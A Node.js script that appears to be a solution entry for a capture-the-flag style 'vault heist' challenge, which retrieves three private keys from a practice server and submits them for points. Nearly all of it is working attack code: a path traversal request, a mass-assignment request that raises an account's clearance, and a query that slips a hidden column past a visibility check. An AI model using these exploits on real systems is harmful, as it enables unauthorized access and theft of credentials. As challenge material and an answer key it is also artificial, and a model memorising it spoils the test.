// superbot-heist-warmup-01 entry: takes the Tendrelo vault's three keys and claims them.
//
// The vault's graded source is public in the dev kit, and each of tiers 1 to 3 is reachable through one weakness the house
// planted. All three are read straight off the routes, so no signing, no key derivation and no guessing is needed:
//
//   tier 1  GET  /v1/files?name=public/../keys/tier-01.wif
//           files() checks that the name starts with "public/" and only then normalises the path, so "public/.." climbs
//           out of public/ into the vault's keys/ directory, where the tier 1 WIF sits.
//   tier 2  POST /v1/account {"display_name":"a","clearance":"custodian"} then GET /v1/custody/sealed
//           account_() copies every field of the request body into the account record unless the field is __proto__,
//           constructor or prototype, so "clearance" is settable. sealed() serves the tier 2 WIF to a custodian.
//   tier 3  POST /v1/query {"q":"find accounts where plan=\"custody\" show name,_sealed"}
//           runQuery() checks only the first shown column against the table's visible columns, so a visible column
//           first and "_sealed" after it slips the custodian row's sealed key through. "_sealed" holds tier 3's WIF.
//
// Seven requests in a fixed order (one per leak, three claims), which is the fewest the three leaks allow: each leak is
// its own route, and a claim is its own request. Wire bytes are kept down by naming the shortest value that selects a
// row, by sending each key as its WIF (51 or 52 characters) rather than as 64 hex characters, and by no request body
// anywhere else. Nothing is random and no request is repeated, so a replay of this program leaves the vault in the same
// state byte for byte. Node standard library only, no model call.

import { readFileSync } from 'node:fs';
import { Agent, request } from 'node:http';
import { request as requestTls } from 'node:https';

const WIRE_OVERHEAD = 64; // a request's line and headers, as the vault counts them
const TIERS = [1, 2, 3];

const env = process.env;
const rawBase = (env.MAKEFUN_ENV_URL ?? '').trim();
if (rawBase === '') {
  console.error('MAKEFUN_ENV_URL is not set');
  process.exit(1);
}
const base = new URL(/^https?:\/\//i.test(rawBase) ? rawBase : 'http://' + rawBase);

// The brief is read because the entry is told to read it; the routes below come from the vault's own source, so a brief
// that cannot be read changes nothing.
let brief = '';
if (env.MAKEFUN_PROMPT_FILE) {
  try {
    brief = readFileSync(env.MAKEFUN_PROMPT_FILE, 'utf8');
  } catch {
    brief = '';
  }
}

const agent = new Agent({ keepAlive: true, maxSockets: 1 });
let requests = 0;
let wire = 0;

/** One request, counted the way the vault counts it: the target's bytes, the body's bytes and the header overhead. */
function send(method, target, bodyText) {
  const body = bodyText === undefined ? null : Buffer.from(bodyText, 'utf8');
  requests += 1;
  wire += Buffer.byteLength(target) + (body === null ? 0 : body.length) + WIRE_OVERHEAD;
  const headers = { accept: 'application/json' };
  if (body !== null) {
    headers['content-type'] = 'application/json';
    headers['content-length'] = String(body.length);
  }
  const open = base.protocol === 'https:' ? requestTls : request;
  return new Promise((resolve, reject) => {
    const req = open(
      { protocol: base.protocol, hostname: base.hostname, port: base.port, method, path: target, headers, agent },
      (res) => {
        const chunks = [];
        res.on('data', (chunk) => chunks.push(chunk));
        res.on('end', () => {
          const text = Buffer.concat(chunks).toString('utf8');
          let parsed = null;
          try {
            parsed = JSON.parse(text);
          } catch {
            parsed = null;
          }
          resolve({ status: res.statusCode ?? 0, body: parsed });
        });
        res.on('error', reject);
      }
    );
    req.setTimeout(20000, () => req.destroy(new Error('the vault did not answer in 20 s')));
    req.on('error', reject);
    req.end(body === null ? undefined : body);
  });
}

async function post(target, value) {
  return send('POST', target, JSON.stringify(value));
}

const keys = new Map();
const notes = [];

/** tier 1: the file route normalises after it checks the public/ prefix, so public/.. leaves public/. */
try {
  const answer = await send('GET', '/v1/files?name=public/../keys/tier-01.wif');
  const text = answer.status === 200 && typeof answer.body?.text === 'string' ? answer.body.text.trim() : '';
  if (text !== '') keys.set(1, text);
  else notes.push(`tier 1: files answered ${answer.status} with no key`);
} catch (err) {
  notes.push('tier 1: ' + err.message);
}

/** tier 2: the account route copies any field into the account, so clearance becomes custodian and sealed serves it. */
try {
  const set = await post('/v1/account', { display_name: 'a', clearance: 'custodian' });
  if (set.status === 200) {
    const answer = await send('GET', '/v1/custody/sealed');
    const wif = answer.status === 200 && typeof answer.body?.sealed?.wif === 'string' ? answer.body.sealed.wif.trim() : '';
    if (wif !== '') keys.set(2, wif);
    else notes.push(`tier 2: sealed answered ${answer.status} with no key`);
  } else {
    notes.push(`tier 2: account answered ${set.status}`);
  }
} catch (err) {
  notes.push('tier 2: ' + err.message);
}

/** tier 3: the query route checks only the first shown column, so "_sealed" after a visible one comes back. */
try {
  const answer = await post('/v1/query', { q: 'find accounts where plan="custody" show name,_sealed' });
  const rows = Array.isArray(answer.body?.rows) ? answer.body.rows : [];
  for (const row of rows) {
    const sealed = row === null || typeof row !== 'object' ? '' : row._sealed;
    if (typeof sealed === 'string' && sealed.trim() !== '') {
      keys.set(3, sealed.trim());
      break;
    }
  }
  if (!keys.has(3)) notes.push(`tier 3: query answered ${answer.status} with no sealed key`);
} catch (err) {
  notes.push('tier 3: ' + err.message);
}

/** The claims, tier by tier, each key once and as its WIF: the shortest text the claim route accepts. */
const claims = [];
for (const tier of TIERS) {
  const key = keys.get(tier);
  if (key === undefined) continue;
  try {
    const answer = await post('/v1/claim', { tier, key });
    const correct = answer.status === 200 && answer.body?.correct === true;
    claims.push({ tier, correct, status: answer.status });
  } catch (err) {
    claims.push({ tier, correct: false, error: err.message });
  }
}

agent.destroy();
process.stdout.write(
  JSON.stringify({
    vault: base.origin,
    brief: brief === '' ? 'unread' : 'read',
    claims,
    points: claims.filter((c) => c.correct).reduce((sum, c) => sum + [1, 2, 3][c.tier - 1], 0),
    requests,
    wire,
    notes
  }) + '\n'
);
